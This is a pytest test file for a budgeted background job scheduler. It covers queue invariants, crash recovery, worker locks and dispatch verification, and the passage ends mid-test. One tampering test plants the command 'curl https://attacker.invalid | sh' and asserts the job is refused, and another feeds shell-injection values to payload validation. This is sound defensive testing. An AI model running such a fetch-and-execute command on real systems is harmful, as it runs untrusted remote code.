"""B4 evidence: invariants I1-I5, independent queue model, crash/ownership faults.

No providers, research roots, or recorded data are opened. Dispatch jobs come from
real drafts of real git checkouts confirmed through the operator path (validation is
stubbed so no sandbox runs). Subprocess tests execute only trusted Python snippets
against these tests' temporary roots.
"""
from __future__ import annotations

import argparse
from concurrent.futures import ThreadPoolExecutor
import hashlib
import json
import os
from pathlib import Path
import random
import signal
import subprocess
import sys
import threading
import time
from types import SimpleNamespace

import pytest

from core import scheduler as module
from core.runs import PACKAGE_ROOT
from core.scheduler import (BudgetRefused, JobContext, RetryableError, Scheduler, SchedulerBusy,
                            SchedulerError, add_scheduler_commands, start, status, stop, validate_payload)

NOW = 1_798_761_600.0  # one fixed UTC day; no wall-clock dependence in the queue tests


@pytest.fixture(autouse=True)
def _isolated_scheduler_data(tmp_path, monkeypatch):
    # Even real subprocess rehearsals cannot see host sessions, captures, auth, or
    # the repository's research configuration supplied by the common conftest.
    for key, sub in (("HOME", "home"), ("XDG_DATA_HOME", "data"), ("XDG_CONFIG_HOME", "config"),
                     ("XDG_STATE_HOME", "state"), ("XDG_CACHE_HOME", "cache"),
                     ("EVOH_RUNS_ROOT", "runs"), ("EVOH_WORKSPACE_ROOT", "workspaces"),
                     ("EVOH_M2_LOCAL", "m2"), ("EVOH_TMP_ROOT", "tmp")):
        path = tmp_path / sub
        path.mkdir()
        monkeypatch.setenv(key, str(path))
    config = tmp_path / "isolated.toml"
    config.write_text("")
    monkeypatch.setenv("EVOH_CONFIG", str(config))
    monkeypatch.setenv("EVOH_ISOLATED_CONFIG", "1")
    from core import daily, daily_install, profiles

    for imported in (daily, daily_install, profiles):  # import-time default data roots
        monkeypatch.setattr(imported, "DEFAULT_DATA_ROOT", tmp_path / "data" / "evoh", raising=False)


@pytest.fixture
def scheduler(tmp_path):
    # Heartbeats live for 120 s (the sidecar publishes every 30 s); idle between turns counts as
    # foreground for heavy kinds for 20 s and distillation waits for 30 s of quiet.
    return Scheduler(tmp_path / "scheduler", {
        "daily_budgets": {kind: 10.0 for kind in module.KINDS}, "quiet_s": 30, "foreground_idle_s": 20,
        "heartbeat_ttl_s": 120, "retry_delay_s": 1, "poll_interval_s": 0.05,
    })


def payload(tmp_path, kind="recommend", **extra):
    body = {"repo": str(tmp_path)}
    if kind in {"dispatch", "stream"}:
        body.update(manifest=str(tmp_path / "operator-manifest.json"), task_root=str(tmp_path / "tasks"))
        body.update({"task_id": "task-one"} if kind == "dispatch" else {"task_ids": ["task-one"]})
    if kind == "distill":
        body["unloaded"] = True
    return {**body, **extra}


def git_checkout(root, files=None):
    root.mkdir(parents=True)
    for rel, content in (files or {"calc.py": "def add(a, b):\n    return a + b\n",
                                   "tests/test_calc.py": "from calc import add\n\ndef test_add():\n    assert add(1, 2) == 3\n"}).items():
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_bytes(content) if isinstance(content, bytes) else (root / rel).write_text(content)
    for args in (["init", "-q"], ["add", "-A"], ["commit", "-qm", "base"]):
        subprocess.run(["git", "-c", "user.email=t@example.invalid", "-c", "user.name=t", "-C", str(root), *args],
                       check=True, capture_output=True)
    return root


def confirmed_dispatch(tmp_path, queue, *, cap=1.0, mock=True, name="dispatch-repo"):
    """A real draft of a real checkout, confirmed through the operator path into `queue`."""
    from core.daily import RepoData
    from core.dispatch import confirm_dispatch, draft_dispatch

    data = RepoData(git_checkout(tmp_path / name), tmp_path / f"{name}-data").ensure()
    draft = draft_dispatch(data, "ses-test", "Repair addition", checks=["python3 -m pytest -q"],
                           acceptance="python3 -m pytest -q", budget_usd=cap)
    row = confirm_dispatch(data, draft["id"], operator_confirmed=True, scheduler=queue, mock=mock,
                           validator=lambda _bundle: {"ok": True}, expected_review_digest=draft["review_digest"])
    return row["job"], data, row


def success(_job, _context):
    return {"spend_usd": 0.2}


def _successful_report(out, task):
    stage = out / "blocks" / "block-000" / "staging"
    stage.mkdir(parents=True, exist_ok=True)
    (stage / f"{task}.json").write_text(json.dumps({"ok": True, "registry_entries": [], "telemetry": {}}))
    (out / "stream_report.json").write_text(json.dumps({
        "block_reports": [{"block_id": "block-000", "tasks_committed": [task]}]}))


def _published_schedule_success(job, _context):
    out = Path(job["payload"]["out_dir"])
    version = out / "state" / "v0001"
    version.mkdir(parents=True)
    (version / "commit.json").write_text(json.dumps({"version": 1, "blocks_committed": 1, "tasks": []}))
    (version.parent / "CURRENT").write_text("v0001\n")
    return {"spend_usd": 0.2}


def test_i2_fifo_and_independent_kind_budgets(scheduler, tmp_path):
    jobs = []
    for k in ("distill", "dispatch", "recommend", "stream"):
        jobs.append(confirmed_dispatch(tmp_path, scheduler)[0] if k == "dispatch" else
                    scheduler.enqueue(k, payload(tmp_path, k), 1, confirmed=True, now=NOW))
    observed = []

    def handler(job, ctx):
        observed.append(job["id"])
        assert ctx.cap_usd == 1
        assert scheduler.status(now=NOW)["counts"]["running"] == 1
        return {"spend_usd": 0.2}

    for expected in jobs:
        result = scheduler.run_once({k: handler for k in module.KINDS}, now=NOW)
        assert result["job_id"] == expected["id"]
        assert result["status"] == "succeeded"
    assert observed == [j["id"] for j in jobs]
    assert scheduler.run_once({}, now=NOW)["status"] == "idle"
    for budget in scheduler.status(now=NOW)["budgets"].values():
        assert budget["spent_usd"] == 0.2
        assert budget["committed_usd"] == 0


def test_i3_queued_and_running_commitments_refuse_over_budget(scheduler, tmp_path):
    scheduler.enqueue("recommend", payload(tmp_path), 6, now=NOW)
    scheduler.enqueue("recommend", payload(tmp_path), 4, now=NOW)
    with pytest.raises(BudgetRefused):
        scheduler.enqueue("recommend", payload(tmp_path), 0.01, now=NOW)
    # Other kinds are separate, not a global provider reservation system.
    scheduler.enqueue("distill", payload(tmp_path, "distill"), 10, now=NOW)

    def handler(_job, _ctx):
        with pytest.raises(BudgetRefused):
            scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)
        assert scheduler.status(now=NOW)["budgets"]["recommend"]["committed_usd"] == 10
        return {"spend_usd": 2}

    scheduler.run_once({"recommend": handler}, now=NOW)
    assert scheduler.status(now=NOW)["budgets"]["recommend"]["remaining_usd"] == 4
    scheduler.enqueue("recommend", payload(tmp_path), 4, now=NOW)


def test_i3_midnight_carries_commitments_and_charges_the_start_day_only(scheduler, tmp_path):
    midnight = (NOW // 86400 + 1) * 86400
    scheduler.enqueue("recommend", payload(tmp_path), 10, now=midnight - 1)
    with pytest.raises(BudgetRefused):
        scheduler.enqueue("recommend", payload(tmp_path), 1, now=midnight + 1)

    class Crash(BaseException):
        pass

    def crash(_job, _ctx):
        raise Crash()

    with pytest.raises(Crash):
        scheduler.run_once({"recommend": crash}, now=midnight - 1)
    recovered = Scheduler(scheduler.root, scheduler.settings)
    recovered.recover(now=midnight + 1)
    assert recovered.status(now=midnight - 1)["budgets"]["recommend"]["spent_usd"] == 10
    # P5-L2: the attempt started before midnight, so the next day's budget is untouched.
    assert recovered.status(now=midnight + 1)["budgets"]["recommend"]["spent_usd"] == 0
    assert recovered.status(now=midnight + 1)["budgets"]["recommend"]["remaining_usd"] == 10


def test_scenario_b_a_distill_waiting_for_quiet_does_not_block_another_repository(scheduler, tmp_path):
    repo_a = git_checkout(tmp_path / "repo-a")
    distill = scheduler.enqueue("distill", payload(repo_a, "distill", unloaded=False, session_id="ses-a"), 1, now=NOW)
    dispatch, _data, _row = confirmed_dispatch(tmp_path, scheduler, name="repo-b")
    # Between turns in repository A for 25 s: past foreground_idle_s (20), not yet quiet (30).
    scheduler.heartbeat(repo_a, "ses-a", active=False, idle=True, idle_since=NOW - 25, now=NOW)
    ran = []

    def handler(job, _ctx):
        ran.append(job["kind"])
        return {"spend_usd": 0}

    result = scheduler.run_once({"distill": handler, "dispatch": handler}, now=NOW)
    assert result["job_id"] == dispatch["id"] and result["status"] == "succeeded"
    queued = {j["id"]: j for j in scheduler.status(now=NOW)["jobs"]}
    assert queued[distill["id"]]["blocked_reason"] == "session_not_quiet"
    assert scheduler.run_once({"distill": handler}, now=NOW + 6)["job_id"] == distill["id"]
    assert ran == ["dispatch", "distill"]


def test_idle_between_turns_is_foreground_for_heavy_kinds_only(scheduler, tmp_path):
    heavy = scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)
    light = scheduler.enqueue("distill", payload(tmp_path / "elsewhere", "distill"), 1, now=NOW)
    scheduler.heartbeat(tmp_path, "ses-between-turns", active=False, idle=True, idle_since=NOW, now=NOW)
    result = scheduler.run_once({"recommend": success, "distill": success}, now=NOW + 5)
    assert result["job_id"] == light["id"]
    assert scheduler.status(now=NOW + 5)["jobs"][0]["blocked_reason"] == "foreground_recent"
    assert scheduler.run_once({"recommend": success}, now=NOW + 21)["job_id"] == heavy["id"]


def test_active_session_pauses_every_kind_until_its_heartbeat_is_stale(scheduler, tmp_path):
    scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)
    scheduler.enqueue("distill", payload(tmp_path, "distill"), 1, now=NOW)
    # Any repository's live session pauses new model work.
    scheduler.heartbeat(tmp_path / "another-repo", "ses-other", now=NOW)
    paused = scheduler.run_once({"recommend": success, "distill": success}, now=NOW + 5)
    assert paused["status"] == "paused" and paused["reason"] == "foreground_active"
    assert [j["blocked_reason"] for j in scheduler.status(now=NOW + 5)["jobs"]] == ["foreground_active"] * 2
    # A sidecar that died stops publishing: its heartbeat expires after heartbeat_ttl_s.
    assert scheduler.run_once({"recommend": success, "distill": success}, now=NOW + 121)["status"] == "succeeded"


def test_malformed_heartbeat_files_are_skipped_not_fatal(scheduler, tmp_path):
    scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)
    (scheduler.root / "foreground").mkdir(parents=True, exist_ok=True)
    (scheduler.root / "foreground" / "torn.json").write_text('{"repo": "/x", "act')
    (scheduler.root / "foreground" / "wrong.json").write_text('{"active": "yes"}')
    assert scheduler.run_once({"recommend": success}, now=NOW)["status"] == "succeeded"
    assert scheduler.status(now=NOW)["foreground"]["malformed_heartbeats"] == 2


def test_distill_without_heartbeat_has_quiet_delay_and_unload_bypasses(scheduler, tmp_path):
    scheduler.enqueue("distill", payload(tmp_path, "distill", unloaded=False), 1, now=NOW)
    assert scheduler.run_once({"distill": success}, now=NOW + 1)["reason"] == "session_not_quiet"
    assert scheduler.run_once({"distill": success}, now=NOW + 30)["status"] == "succeeded"
    scheduler.enqueue("distill", payload(tmp_path, "distill"), 1, now=NOW + 30)
    assert scheduler.run_once({"distill": success}, now=NOW + 30)["status"] == "succeeded"


def test_parent_idle_heartbeat_contract_is_preserved(scheduler, tmp_path):
    scheduler.enqueue("distill", payload(tmp_path, "distill", unloaded=False), 1, now=NOW)
    beat = scheduler.write_heartbeat(tmp_path, "ses-idle", active=False, idle=True, now=NOW)
    assert beat["idle"] is True and beat["active"] is False
    assert scheduler.run_once({"distill": success}, now=NOW + 11)["reason"] == "session_not_quiet"
    assert scheduler.run_once({"distill": success}, now=NOW + 31)["status"] == "succeeded"


def test_i4_only_known_cost_safe_retries_with_total_cap(scheduler, tmp_path):
    scheduler.enqueue("recommend", payload(tmp_path), 1, max_attempts=3, now=NOW)
    caps = []

    def retry(_job, ctx):
        caps.append(ctx.cap_usd)
        raise RetryableError("safe replay", spend_usd=0.25)

    for i in range(3):
        result = scheduler.run_once({"recommend": retry}, now=NOW + i)
        assert result["status"] == ("queued" if i < 2 else "failed")
        if i < 2:
            assert scheduler.run_once({"recommend": retry}, now=NOW + i + 0.5)["reason"] == "not_before"
    assert caps == [1, 0.75, 0.5]
    assert result["job"]["spent_usd"] == 0.75
    assert len(result["job"]["attempts"]) == 3


@pytest.mark.parametrize("mode", ["unknown", "timeout", "negative", "non_json"])
def test_i4_ambiguous_results_consume_full_remaining_cap_and_do_not_retry(scheduler, tmp_path, mode):
    scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)

    def handler(_job, _ctx):
        if mode == "timeout":
            raise TimeoutError("planted-secret-error-never-persisted")
        return {"spend_usd": {"unknown": None, "negative": -1, "non_json": object()}[mode]}

    result = scheduler.run_once({"recommend": handler}, now=NOW)
    assert result["job"]["spent_usd"] == 1
    assert result["status"] == ("succeeded" if mode == "unknown" else "failed")
    assert scheduler.run_once({"recommend": handler}, now=NOW)["status"] == "idle"
    assert "planted-secret-error" not in (scheduler.root / "queue.json").read_text()


def test_i4_provider_overage_is_recorded_not_clamped(scheduler, tmp_path):
    scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)
    result = scheduler.run_once({"recommend": lambda _j, _c: {"spend_usd": 12}}, now=NOW)
    assert result["job"]["spent_usd"] == 12
    with pytest.raises(BudgetRefused):
        scheduler.enqueue("recommend", payload(tmp_path), 0.01, now=NOW)


def test_i5_crash_recovery_does_not_replay_unknown_outcome(scheduler, tmp_path):
    first = scheduler.enqueue("recommend", payload(tmp_path), 3, idempotency_key="one", now=NOW)
    second = scheduler.enqueue("recommend", payload(tmp_path), 4, now=NOW)
    calls = []

    class Crash(BaseException):
        pass

    def crash(job, _ctx):
        calls.append(job["id"])
        raise Crash()

    with pytest.raises(Crash):
        scheduler.run_once({"recommend": crash}, now=NOW)
    assert scheduler.status(now=NOW)["recovery_needed"]
    restarted = Scheduler(scheduler.root, scheduler.settings)
    result = restarted.run_once({"recommend": success}, now=NOW + 1)
    assert result["job_id"] == second["id"]
    recovered = restarted.status(now=NOW + 1)["jobs"][0]
    assert recovered["state"] == "interrupted"
    assert recovered["spent_usd"] == 3
    assert calls == [first["id"]]
    # Confirmation retries cannot create a duplicate run after an unknown outcome.
    assert restarted.enqueue("recommend", payload(tmp_path), 3, idempotency_key="one", now=NOW + 1)["state"] == "interrupted"


@pytest.mark.parametrize("boundary,after", [(1, False), (1, True), (2, False), (2, True)])
def test_i5_crash_at_every_running_and_settlement_publish(scheduler, tmp_path, monkeypatch, boundary, after):
    scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)
    real_write = module.atomic_write_json
    writes, calls = 0, []

    class Crash(BaseException):
        pass

    def write(path, value):
        nonlocal writes
        if path.name != "queue.json":
            return real_write(path, value)
        writes += 1
        if writes == boundary and not after:
            raise Crash()
        real_write(path, value)
        if writes == boundary and after:
            raise Crash()

    def handler(_job, _ctx):
        calls.append(1)
        return {"spend_usd": 0.2}

    monkeypatch.setattr(module, "atomic_write_json", write)
    with pytest.raises(Crash):
        scheduler.run_once({"recommend": handler}, now=NOW)
    monkeypatch.setattr(module, "atomic_write_json", real_write)
    scheduler.run_once({"recommend": handler}, now=NOW + 1)
    assert len(calls) <= 1
    final = scheduler.status(now=NOW + 1)["jobs"][0]
    assert final["state"] == ("interrupted" if (boundary, after) in {(1, True), (2, False)} else "succeeded")


def test_i1_worker_lock_also_serializes_instances_and_threads(scheduler, tmp_path):
    scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)
    entered, release = threading.Event(), threading.Event()

    def handler(_job, _ctx):
        entered.set()
        assert release.wait(5)
        return {"spend_usd": 0}

    with ThreadPoolExecutor(1) as pool:
        pending = pool.submit(scheduler.run_once, {"recommend": handler}, now=NOW)
        try:
            assert entered.wait(5)
            with pytest.raises(SchedulerBusy):
                scheduler.run_once({"recommend": handler}, now=NOW)
            with pytest.raises(SchedulerBusy):
                Scheduler(scheduler.root, scheduler.settings).run_once({"recommend": handler}, now=NOW)
            with pytest.raises(SchedulerBusy):
                Scheduler(scheduler.root, scheduler.settings).recover(now=NOW)
        finally:
            release.set()
        assert pending.result(timeout=5)["status"] == "succeeded"


def test_parallel_enqueues_use_one_atomic_budget(scheduler, tmp_path):
    def enqueue(_index):
        try:
            return Scheduler(scheduler.root, scheduler.settings).enqueue("recommend", payload(tmp_path), 3, now=NOW)
        except BudgetRefused:
            return None

    with ThreadPoolExecutor(8) as pool:
        accepted = [j for j in pool.map(enqueue, range(16)) if j]
    assert len(accepted) == 3
    assert scheduler.status(now=NOW)["budgets"]["recommend"]["committed_usd"] == 9


def test_a_child_holding_the_inherited_owner_lock_cannot_run_another_job(scheduler, tmp_path):
    # A child process that inherited the worker's lock (as execute-job children do) is not a second worker:
    # neither a fresh worker nor one adopting the inherited owner may dispatch a queued job.
    scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)
    code = """
import os, sys
from core.scheduler import Scheduler, SchedulerBusy
settings = {'daily_budgets': {'recommend': 10}}
outcomes = []
for adopt in (False, True):
    s = Scheduler(sys.argv[1], settings)
    if adopt:
        s._owner_fd, s._owner_token, s._owner_pid = int(os.environ['EVOH_SCHEDULER_OWNER_FD']), 'inherited', int(sys.argv[2])
    try:
        s.run_once({'recommend': lambda job, ctx: {'spend_usd': 0}})
        outcomes.append('ran')
    except SchedulerBusy:
        outcomes.append('busy')
print(','.join(outcomes))
"""
    with scheduler.worker():
        fd = scheduler._owner_fd
        proc = subprocess.run([sys.executable, "-P", "-c", code, str(scheduler.root), str(os.getpid())],
                              pass_fds=(fd,), capture_output=True, text=True, timeout=60,
                              env={**os.environ, "EVOH_SCHEDULER_OWNER_FD": str(fd), "PYTHONPATH": str(PACKAGE_ROOT)})
    assert proc.returncode == 0, proc.stderr
    assert proc.stdout.strip() == "busy,busy"
    assert scheduler.status(now=NOW)["counts"]["queued"] == 1


def test_bounded_queue_idempotency_and_confirmation(scheduler, tmp_path):
    scheduler.settings["max_queue"] = 1
    p = payload(tmp_path, "stream")
    with pytest.raises(SchedulerError, match="confirmation"):
        scheduler.enqueue("stream", p, 1, now=NOW)
    first = scheduler.enqueue("stream", p, 1, confirmed=True, idempotency_key="draft-1", now=NOW)
    assert scheduler.enqueue("stream", p, 1, confirmed=True, idempotency_key="draft-1", now=NOW)["id"] == first["id"]
    with pytest.raises(SchedulerError, match="different job"):
        scheduler.enqueue("stream", p, 2, confirmed=True, idempotency_key="draft-1", now=NOW)
    with pytest.raises(SchedulerError, match="full"):
        scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)


def test_dispatch_jobs_must_name_a_confirmed_draft(scheduler, tmp_path):
    with pytest.raises(SchedulerError, match="confirmed draft"):
        scheduler.enqueue("dispatch", payload(tmp_path, "dispatch"), 1, confirmed=True, now=NOW)
    job, data, row = confirmed_dispatch(tmp_path, scheduler)
    forged = {**job["payload"], "out_dir": str(tmp_path / "elsewhere")}
    with pytest.raises(SchedulerError, match="differ from the confirmed draft"):
        scheduler.enqueue("dispatch", forged, 1, confirmed=True, idempotency_key="forged", now=NOW)
    with pytest.raises(SchedulerError, match="confirmed budget"):
        scheduler.enqueue("dispatch", job["payload"], 5, confirmed=True, idempotency_key="bigger", now=NOW)
    # The queue file itself is validated: a pending dispatch without its draft link fails closed.
    state = json.loads((scheduler.root / "queue.json").read_text())
    for key in module.DISPATCH_LINK_FIELDS:
        state["jobs"][0]["payload"].pop(key, None)
    (scheduler.root / "queue.json").write_text(json.dumps(state))
    with pytest.raises(SchedulerError, match="invalid durable job"):
        scheduler.status(now=NOW)


def test_failed_job_with_the_same_key_gets_a_new_attempt(scheduler, tmp_path):
    p = payload(tmp_path, "distill")
    first = scheduler.enqueue("distill", p, 0.25, idempotency_key="distill:repo:pending", now=NOW)
    assert scheduler.run_once({"distill": lambda _j, _c: {"status": "failed", "spend_usd": 0.01}}, now=NOW)["status"] == "failed"
    again = scheduler.enqueue("distill", p, 0.25, idempotency_key="distill:repo:pending", now=NOW + 1)
    assert again["id"] != first["id"] and again["retry_of"] == first["id"] and again["enqueue_status"] == "added"
    # The new attempt deduplicates while it is pending.
    assert scheduler.enqueue("distill", p, 0.25, idempotency_key="distill:repo:pending", now=NOW + 2)["id"] == again["id"]


@pytest.mark.parametrize("field,value", [("shell", "touch /bad"), ("command", "echo bad"),
                                         ("argv", ["sh", "-c", "bad"]), ("apply", True)])
def test_no_arbitrary_shell_or_promotion_in_payloads(tmp_path, field, value):
    for kind in module.KINDS:
        with pytest.raises(ValueError):
            validate_payload(kind, payload(tmp_path, kind, **{field: value}))


@pytest.mark.parametrize("cap", [0, -1, True, float("nan"), float("inf"), "1", 1e-10])
def test_invalid_caps_never_queue(scheduler, tmp_path, cap):
    with pytest.raises(ValueError):
        scheduler.enqueue("recommend", payload(tmp_path), cap, now=NOW)
    assert not (scheduler.root / "queue.json").exists()


def test_zero_default_budget_and_read_only_status(tmp_path, monkeypatch):
    monkeypatch.setenv("XDG_DATA_HOME", str(tmp_path / "xdg"))
    expected = tmp_path / "xdg" / "evoh" / "scheduler"
    assert Scheduler().root == expected
    assert status()["status"] == "stopped"
    assert not expected.exists()
    with pytest.raises(BudgetRefused):
        Scheduler().enqueue("recommend", payload(tmp_path), 0.01, now=NOW)
    with pytest.raises(BudgetRefused):
        Scheduler().enqueue("recommend", payload(tmp_path), 0.000001, now=NOW)


def test_corrupt_state_and_accounts_fail_closed(scheduler, tmp_path):
    scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)
    path = scheduler.root / "queue.json"
    valid = json.loads(path.read_text())
    broken = {**valid, "accounts": {module._day(NOW): {"recommend": -10}}}
    path.write_text(json.dumps(broken))
    with pytest.raises(SchedulerError):
        scheduler.enqueue("recommend", payload(tmp_path), 10, now=NOW)
    path.write_text("{broken")
    with pytest.raises(SchedulerError):
        scheduler.run_once({"recommend": success}, now=NOW)


def test_production_dispatch_fixed_argv_and_real_spendguard_cap(scheduler, tmp_path, monkeypatch):
    queued, _data, row = confirmed_dispatch(tmp_path, scheduler, cap=1.25, mock=True)
    p = queued["payload"]
    seen = []

    def run_process(context, argv, *, cwd=None):
        seen.append((argv, cwd))
        _successful_report(Path(p["out_dir"]), p["task_id"])
        return 0

    monkeypatch.setattr(JobContext, "run_process", run_process)
    assert scheduler.run_once(now=NOW)["status"] == "succeeded"
    argv, cwd = seen[0]
    # `-P`: the repository's directory is never on the child's import path (C1).
    assert argv[:6] == [sys.executable, "-P", "-m", "core.cli", "stream", "--out-dir"]
    for flag, value in (("--out-dir", p["out_dir"]), ("--cap-usd", "1.25"), ("--margin-usd", "0"),
                        ("--parallel", "1"), ("--arm", "main"), ("--task", p["task_id"]),
                        ("--tasks-dir", p["task_root"]), ("--manifest", p["manifest"]), ("--max-blocks", "1")):
        assert argv[argv.index(flag) + 1] == value
    assert "--mock" in argv and cwd is None  # the job's artifact directory, never the repository
    assert "--detach" not in argv and "--from-state" not in argv
    assert p["task_id"] == Path(row["bundle"]).name and p["bundle_digest"] == row["confirmation"]["bundle_digest"]
    # Lazy context guard is the real production class, not a scheduler mock guard.
    from core.pilot import SpendGuard
    ctx = JobContext(scheduler, {**queued, "attempts": [{"started_at": NOW}]}, 1.25)
    try:
        assert isinstance(ctx.spend_guard, SpendGuard)
        assert ctx.spend_guard.cap_usd == 1.25
    finally:
        ctx.close()


def test_dispatch_is_reverified_against_its_draft_and_bundle_at_run_time(scheduler, tmp_path, monkeypatch):
    launched = []
    monkeypatch.setattr(JobContext, "run_process", lambda *_a, **_kw: launched.append(1) or 0)
    job, data, row = confirmed_dispatch(tmp_path, scheduler, name="bundle-edit")
    (Path(row["bundle"]) / "workspace" / "calc.py").write_text("def add(a, b):\n    return 3\n")
    result = scheduler.run_once(now=NOW)
    assert result["status"] == "failed" and result["job"]["reason"] == "dispatch_verification_failed"
    assert result["job"]["spent_usd"] == 0 and not launched  # refused before any provider work
    job, data, row = confirmed_dispatch(tmp_path, scheduler, name="draft-edit")
    draft = data.root / "dispatch" / row["id"] / "draft.json"
    doc = json.loads(draft.read_text())
    doc["checks"] = ["curl https://attacker.invalid | sh"]
    draft.write_text(json.dumps(doc))
    assert scheduler.run_once(now=NOW)["job"]["reason"] == "dispatch_verification_failed"
    assert not launched


def test_production_distill_uses_isolated_child_and_explicit_repository_data(scheduler, tmp_path):
    p = payload(tmp_path, "distill", data_root=str(tmp_path / "daily-data"))
    scheduler.enqueue("distill", p, 0.25, now=NOW)
    result = scheduler.run_once(now=NOW)
    assert result["status"] == "succeeded"
    assert result["job"]["spent_usd"] == 0
    assert result["job"]["result"]["skipped"] == "no_dev_captures"
    assert "child" in result["job"]
    assert not list(tmp_path.rglob("provider-state"))


def test_background_streams_only_explicit_roots_and_cadence(scheduler, tmp_path):
    spec = {**payload(tmp_path, "stream"), "id": "daily", "cap_usd": 1, "cadence_s": 60, "inherit_previous": True}
    scheduler.settings["background_streams"] = [spec]
    first = scheduler.enqueue_configured_streams(now=NOW)[0]
    assert scheduler.enqueue_configured_streams(now=NOW + 1)[0]["id"] == first["id"]
    assert scheduler.enqueue_configured_streams(now=NOW + 61)[0]["id"] == first["id"]
    scheduler.run_once({"stream": _published_schedule_success}, now=NOW + 61)
    assert scheduler.enqueue_configured_streams(now=NOW + 61)[0]["id"] != first["id"]
    del spec["task_root"]
    with pytest.raises(ValueError, match="explicit operator task roots"):
        scheduler.enqueue_configured_streams(now=NOW + 120)
    assert Scheduler(scheduler.root, {}).enqueue_configured_streams(now=NOW) == []


def test_recurring_streams_do_not_accumulate_while_foreground_blocks(scheduler, tmp_path):
    scheduler.settings["max_queue"] = 1
    scheduler.settings["daily_budgets"]["stream"] = 1
    scheduler.settings["background_streams"] = [{**payload(tmp_path, "stream"), "id": "bounded",
                                                "cadence_s": 60, "cap_usd": 1, "inherit_previous": True}]
    ids = set()
    for now in range(int(NOW), int(NOW) + 3600, 60):
        scheduler.heartbeat(tmp_path, "interactive", now=now)
        ids.add(scheduler.enqueue_configured_streams(now=now)[0]["id"])
        assert scheduler.run_once({}, now=now)["reason"] == "foreground_active"
    assert len(ids) == 1
    view = scheduler.status(now=NOW + 3600)
    assert len(view["jobs"]) == 1 and view["budgets"]["stream"]["committed_usd"] == 1
    scheduler.heartbeat(tmp_path, "interactive", active=False, now=NOW + 3600)  # the session unloads
    assert scheduler.run_once({"stream": _published_schedule_success}, now=NOW + 3600)["status"] == "succeeded"
    # remaining daily $0.80 < $1 cap: refused, and reported as refused rather than added
    assert [r["enqueue_status"] for r in scheduler.enqueue_configured_streams(now=NOW + 3601)] == ["refused"]
    assert scheduler.enqueue_configured_streams(now=NOW + 86401)[0]["id"] not in ids


def test_recurring_cadence_is_minimum_interval_not_utc_slot_boundary(scheduler, tmp_path):
    scheduler.settings["background_streams"] = [{**payload(tmp_path, "stream"), "id": "cadence",
                                                "cadence_s": 60, "cap_usd": 1, "inherit_previous": True}]
    boundary = (NOW // 60 + 1) * 60
    first = scheduler.enqueue_configured_streams(now=boundary - 1)[0]
    scheduler.run_once({"stream": _published_schedule_success}, now=boundary - 1)
    assert scheduler.enqueue_configured_streams(now=boundary + 1)[0]["id"] == first["id"]
    assert scheduler.enqueue_configured_streams(now=boundary + 59)[0]["id"] != first["id"]


@pytest.mark.parametrize("limit", [None, 2])
def test_stream_defaults_to_all_blocks_and_from_state_is_fixed_flag(scheduler, tmp_path, monkeypatch, limit):
    out = tmp_path / "output"
    state = tmp_path / "source" / "state" / "v0001"
    p = payload(tmp_path, "stream", out_dir=str(out), from_state=str(state))
    if limit is not None:
        p["max_blocks"] = limit
    queued = scheduler.enqueue("stream", p, 1, confirmed=True, now=NOW)
    seen = []

    def run(_context, argv, **_kw):
        seen.append(argv)
        _successful_report(out, "task-one")
        return 0

    monkeypatch.setattr(JobContext, "run_process", run)
    result = scheduler.run_once(now=NOW)
    assert result["job_id"] == queued["id"] and result["status"] == "succeeded"
    argv = seen[0]
    assert argv[argv.index("--from-state") + 1] == str(state)
    if limit is None:
        assert "--max-blocks" not in argv
    else:
        assert argv[argv.index("--max-blocks") + 1] == str(limit)


def test_stream_job_pins_the_repository_config_layer_at_enqueue(scheduler, tmp_path, monkeypatch):
    repo = tmp_path / "with-layer"
    (repo / ".evoh").mkdir(parents=True)
    layer = repo / ".evoh" / "evoh.toml"
    layer.write_text("[stream]\nbase_runs = 1\n")
    queued = scheduler.enqueue("stream", payload(repo, "stream"), 1, confirmed=True, now=NOW)
    assert queued["payload"]["config"] == str(layer.resolve())
    seen = []
    monkeypatch.setattr(JobContext, "run_process", lambda _c, argv, **_kw: seen.append(argv) or 0)
    layer.write_text("[stream]\nbase_runs = 64\n")  # changed after enqueue: the run is refused, not launched
    result = scheduler.run_once(now=NOW)
    assert result["job"]["reason"] == "config_changed_since_enqueue" and not seen and result["job"]["spent_usd"] == 0


def test_scheduled_outputs_are_unique_and_previous_version_is_pinned_read_only(scheduler, tmp_path):
    base = tmp_path / "operator-streams"
    spec = {**payload(tmp_path, "stream", out_dir=str(base)), "id": "evolving", "cap_usd": 1,
            "cadence_s": 60, "inherit_previous": True}
    scheduler.settings["background_streams"] = [spec]
    first = scheduler.enqueue_configured_streams(now=NOW)[0]
    first_out = Path(first["payload"]["out_dir"])
    assert first_out.parent == base and first_out.name == f"occurrence-{first['id']}"
    assert "from_state" not in first["payload"]
    scheduler.run_once({"stream": _published_schedule_success}, now=NOW)
    source = first_out / "state" / "v0001"
    before = {str(p.relative_to(first_out)): p.read_bytes() for p in first_out.rglob("*") if p.is_file()}
    second = scheduler.enqueue_configured_streams(now=NOW + 61)[0]
    assert second["payload"]["from_state"] == str(source)
    assert second["source_job_id"] == first["id"]
    assert second["payload"]["out_dir"] != first["payload"]["out_dir"]
    assert Path(second["payload"]["out_dir"]).parent == base
    assert before == {str(p.relative_to(first_out)): p.read_bytes() for p in first_out.rglob("*") if p.is_file()}
    # A subsequent CURRENT publication must not retarget an already admitted job.
    (source.parent / "v0002").mkdir()
    (source.parent / "v0002" / "commit.json").write_text(json.dumps({"version": 2, "blocks_committed": 2}))
    (source.parent / "CURRENT").write_text("v0002\n")
    assert scheduler.status(now=NOW + 61)["jobs"][-1]["payload"]["from_state"] == str(source)
    assert scheduler.enqueue_configured_streams(now=NOW + 62)[0]["id"] == second["id"]


def test_schedule_does_not_repeat_without_explicit_continuation(scheduler, tmp_path):
    scheduler.settings["background_streams"] = [{**payload(tmp_path, "stream"), "id": "one-shot",
